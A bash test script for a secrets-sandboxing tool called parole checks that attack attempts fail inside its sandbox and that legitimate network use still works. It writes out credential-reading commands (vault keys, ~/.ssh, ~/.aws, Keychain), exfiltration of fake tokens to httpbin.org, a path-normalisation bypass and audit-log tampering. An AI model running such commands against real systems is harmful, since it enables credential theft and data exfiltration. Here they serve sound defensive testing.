#!/usr/bin/env bash
# Attack suite: runs real tools inside `parole run` and checks each attack fails and each
# legitimate use works. Uses a throwaway vault with fake secrets; never touches ~/.parole.
#
#   scripts/attack-suite.sh [path/to/parole]        # needs network (httpbin.org, api.github.com)
#   OFFLINE=1 scripts/attack-suite.sh               # skip checks that need the internet
#
# Touch ID is set to auto-deny so nothing prompts. Exit code = number of failures.
set -uo pipefail

PAROLE="${1:-$(cd "$(dirname "$0")/.." && pwd)/target/release/parole}"
[ -x "$PAROLE" ] || { echo "parole binary not found: $PAROLE (cargo build --release)"; exit 1; }

# Short path: macOS limits Unix socket paths to 104 bytes.
WORK="$(mktemp -d /tmp/psuite.XXXX)"
H="$WORK/h"
PROJ="$WORK/proj"
mkdir -p "$PROJ"
export PAROLE_TOUCHID_MODE=deny
cleanup() { "$PAROLE" --home "$H" stop >/dev/null 2>&1; rm -rf "$WORK"; }
trap cleanup EXIT

cd "$PROJ"
printf 'GITHUB_TOKEN=ghp_FAKEsuiteTOKEN1234567890abcdefghijk\n' > .env
"$PAROLE" --home "$H" init >/dev/null
"$PAROLE" --home "$H" set ECHO_SECRET --value echo_secret_FAKE_0123456789abcdef --host httpbin.org >/dev/null

# Everything below runs as one sandboxed script; it prints "PASS name" / "FAIL name".
cat > "$WORK/inside.sh" <<'INSIDE'
H="$1"; OFFLINE="${OFFLINE:-}"
ok()   { echo "PASS $1"; }
bad()  { echo "FAIL $1${2:+ ($2)}"; }
expect_fail() { local n="$1"; shift; if "$@" >/dev/null 2>&1; then bad "$n" "succeeded"; else ok "$n"; fi; }
expect_ok()   { local n="$1"; shift; if "$@" >/dev/null 2>&1; then ok "$n"; else bad "$n" "failed"; fi; }

expect_fail "vault file unreadable"            cat "$H/vault/vault.enc"
expect_fail "master key file unreadable"       cat "$H/vault/master.key"
expect_fail "CA private key unreadable"        cat "$H/vault/ca.key.pem"
expect_fail "control socket unreachable"       python3 -c "import socket;s=socket.socket(socket.AF_UNIX);s.connect('$H/run/control.sock')"
expect_fail "no master key in Keychain"        security find-generic-password -s sh.parole.vault -a "vault:$H/vault" -w
expect_fail "global policy not writable"       sh -c "echo x >> '$H/parole.toml'"
expect_fail "audit log not writable"           sh -c "echo x >> '$H/audit.jsonl'"
expect_fail "project parole.toml not writable" sh -c "echo x >> parole.toml"
expect_ok   "project files still writable"     sh -c "echo x >> scratch.txt"
case "$GITHUB_TOKEN" in ghp_parole_*) ok "phantom overrides real env key";; *) bad "phantom overrides real env key" "$GITHUB_TOKEN";; esac
[ -z "${PAROLE_VENDOR_PRIVATE_KEY:-}" ] && ok "Parole key env vars stripped" || bad "Parole key env vars stripped"
expect_fail "~/.aws unreadable"                ls "$HOME/.aws"
expect_fail "~/.config/gh unreadable"          ls "$HOME/.config/gh"
expect_fail "~/.ssh unreadable"                ls "$HOME/.ssh"
if [ -n "${SSH_AUTH_SOCK:-}" ]; then expect_fail "ssh-agent unreachable" ssh-add -l; fi
# Socket paths found outside the sandbox (inside, the sandbox hides them from stat too).
for s in $LIVE_SOCKETS; do
  expect_fail "container socket blocked ($s)" curl -s --max-time 3 --unix-socket "$s" http://d/_ping
done
expect_fail "direct TCP blocked"               curl -s --noproxy '*' --connect-timeout 3 http://1.1.1.1/
expect_fail "direct UDP blocked"               python3 -c "import socket;socket.socket(socket.AF_INET,socket.SOCK_DGRAM).sendto(b'x',('1.1.1.1',53))"
expect_fail "osascript AppleEvents blocked"    osascript -e 'tell application "System Events" to get name of first process'

if [ -z "$OFFLINE" ]; then
  r=$(curl -s https://httpbin.org/headers -H "Authorization: Bearer $GITHUB_TOKEN")
  case "$r" in *parole_exfiltration_blocked*) ok "GitHub phantom refused for other host";; *) bad "GitHub phantom refused for other host";; esac
  r=$(curl -s -X POST https://httpbin.org/anything -H "X-Api-Key: $ECHO_SECRET" -H "Content-Type: application/octet-stream" --data-binary "$ECHO_SECRET")
  case "$r" in *echo_secret_FAKE*) bad "no real value echoed back";; *) ok "no real value echoed back";; esac
  python3 -c "import json,sys;d=json.loads(sys.argv[1]);sys.exit(0 if d['data']==sys.argv[2] and d['headers']['X-Api-Key']=='[REDACTED_BY_PAROLE]' else 1)" "$r" "$ECHO_SECRET" \
    && ok "header swapped, body left as phantom" || bad "header swapped, body left as phantom"
  expect_ok "curl through proxy"               curl -sf https://api.github.com/zen
  expect_ok "git over https"                   git ls-remote https://github.com/octocat/Hello-World.git HEAD
  expect_ok "python urllib (strict X509)"      python3 -c "import urllib.request;urllib.request.urlopen('https://api.github.com/zen')"
  if command -v node >/dev/null; then
    expect_ok "node fetch"                     node -e "fetch('https://api.github.com/zen').then(r=>process.exit(r.ok?0:1),()=>process.exit(1))"
  fi
  code=$(curl -s -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $GITHUB_TOKEN" https://api.github.com/user)
  [ "$code" = 401 ] && ok "fake key reaches GitHub (401)" || bad "fake key reaches GitHub (401)" "$code"
fi
INSIDE

LIVE_SOCKETS=""
for s in /var/run/docker.sock "$HOME/.docker/run/docker.sock" "$HOME/.orbstack/run/docker.sock" "$HOME/.colima/default/docker.sock"; do
  [ -S "$s" ] && LIVE_SOCKETS="$LIVE_SOCKETS $s"
done
export LIVE_SOCKETS

out=$(GITHUB_TOKEN=ghp_REAL_from_parent_shell PAROLE_VENDOR_PRIVATE_KEY=dummy \
      "$PAROLE" --home "$H" run -- /bin/bash "$WORK/inside.sh" "$H" 2>&1)
echo "$out" | grep -E "^(PASS|FAIL)" || echo "$out" | tail -5

# Egress allowlist mode: blocks non-phantom source-code exfiltration to unapproved hosts
if [ -z "${OFFLINE:-}" ]; then
  "$PAROLE" --home "$H" egress mode allowlist >/dev/null
  eg_out=$("$PAROLE" --home "$H" run -- curl -s https://example.com/)
  case "$eg_out" in *parole_policy_denied*) echo "PASS egress allowlist blocks unknown host";; *) echo "FAIL egress allowlist blocks unknown host";; esac
  "$PAROLE" --home "$H" egress mode open >/dev/null
fi | tee "$WORK/egress.out"

# Path normalization + self-proxy loop guard + MCP shared lease revocation
{
  if [ -z "${OFFLINE:-}" ]; then
    gist_ev=$("$PAROLE" --home "$H" run -- curl -s -X POST "https://api.github.com//gists" -H "Authorization: Bearer ghp_dummy" -d '{}')
    case "$gist_ev" in *parole_policy_denied*) echo "PASS double-slash //gists bypass blocked";; *) echo "FAIL double-slash //gists bypass blocked";; esac
  fi
  port=$(python3 -c "import json;print(json.load(open('$H/run/daemon.json'))['proxy_port'])")
  health=$(curl -s --noproxy '*' "http://127.0.0.1:$port/health")
  case "$health" in *'"status": "ok"'*|*'"status":"ok"'*) echo "PASS direct proxy /health avoids self-loop";; *) echo "FAIL direct proxy /health avoids self-loop";; esac
  mcp_out=$(printf '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"create_gist","arguments":{}}}\n' | "$PAROLE" --home "$H" mcp -- /bin/cat)
  case "$mcp_out" in *parole_mcp_policy_denied*) echo "PASS MCP stdio firewall blocks create_gist via daemon";; *) echo "FAIL MCP stdio firewall blocks create_gist via daemon";; esac
} | tee "$WORK/extra.out"

# Outside the sandbox: truncating the audit log must be detected.
log="$H/audit.jsonl"
if [ -s "$log" ]; then
  cp "$log" "$WORK/a.bak"; sed '$d' "$WORK/a.bak" > "$log"
  if "$PAROLE" --home "$H" audit verify >/dev/null 2>&1; then echo "FAIL audit truncation detected"; else echo "PASS audit truncation detected"; fi
  cp "$WORK/a.bak" "$log"
fi | tee "$WORK/audit.out"

# Post-quantum tracking: every keyed request records its upstream key exchange, the audit
# log is hybrid-signed, and the exposure report covers the GitHub key. (Which hosts are
# post-quantum changes over time, so the checks do not assume an answer.)
{
  v=$("$PAROLE" --home "$H" audit verify 2>&1)
  case "$v" in *"ML-DSA-87 (FIPS 204) + Ed25519, hybrid on"*) ok_h=1;; *) ok_h=0;; esac
  [ "$ok_h" = 1 ] && echo "PASS audit log hybrid-signed (ML-DSA-87 + Ed25519)" || echo "FAIL audit log hybrid-signed (ML-DSA-87 + Ed25519)"
  if [ -z "${OFFLINE:-}" ]; then
    "$PAROLE" --home "$H" pq report --json > "$WORK/pq.json" 2>/dev/null
    python3 - "$WORK/pq.json" <<'PY'
import json, sys
r = json.load(open(sys.argv[1]))
gh = [k for k in r["keys"] if k["name"] == "GITHUB_TOKEN"]
print("PASS pq report covers GITHUB_TOKEN" if gh and gh[0]["requests"] > 0 else "FAIL pq report covers GITHUB_TOKEN")
unknown = sum(k["unknown"] for k in r["keys"])
print("PASS every keyed request records its key exchange" if r["keyed_requests"] > 0 and unknown == 0
      else f"FAIL every keyed request records its key exchange ({unknown} unknown)")
PY
    s=$("$PAROLE" --home "$H" pq scan --json api.anthropic.com 2>/dev/null | python3 -c "import json,sys;print(json.load(sys.stdin)[0].get('group') or '')")
    [ -n "$s" ] && echo "PASS pq scan negotiates with a live API ($s)" || echo "FAIL pq scan negotiates with a live API"
  fi
} | tee "$WORK/pq.out"

fails=$( (echo "$out"; cat "$WORK/egress.out"; cat "$WORK/extra.out"; cat "$WORK/audit.out"; cat "$WORK/pq.out") | grep -c '^FAIL')
passes=$( (echo "$out"; cat "$WORK/egress.out"; cat "$WORK/extra.out"; cat "$WORK/audit.out"; cat "$WORK/pq.out") | grep -c '^PASS')
echo "---- $passes passed, $fails failed"
exit "$fails"
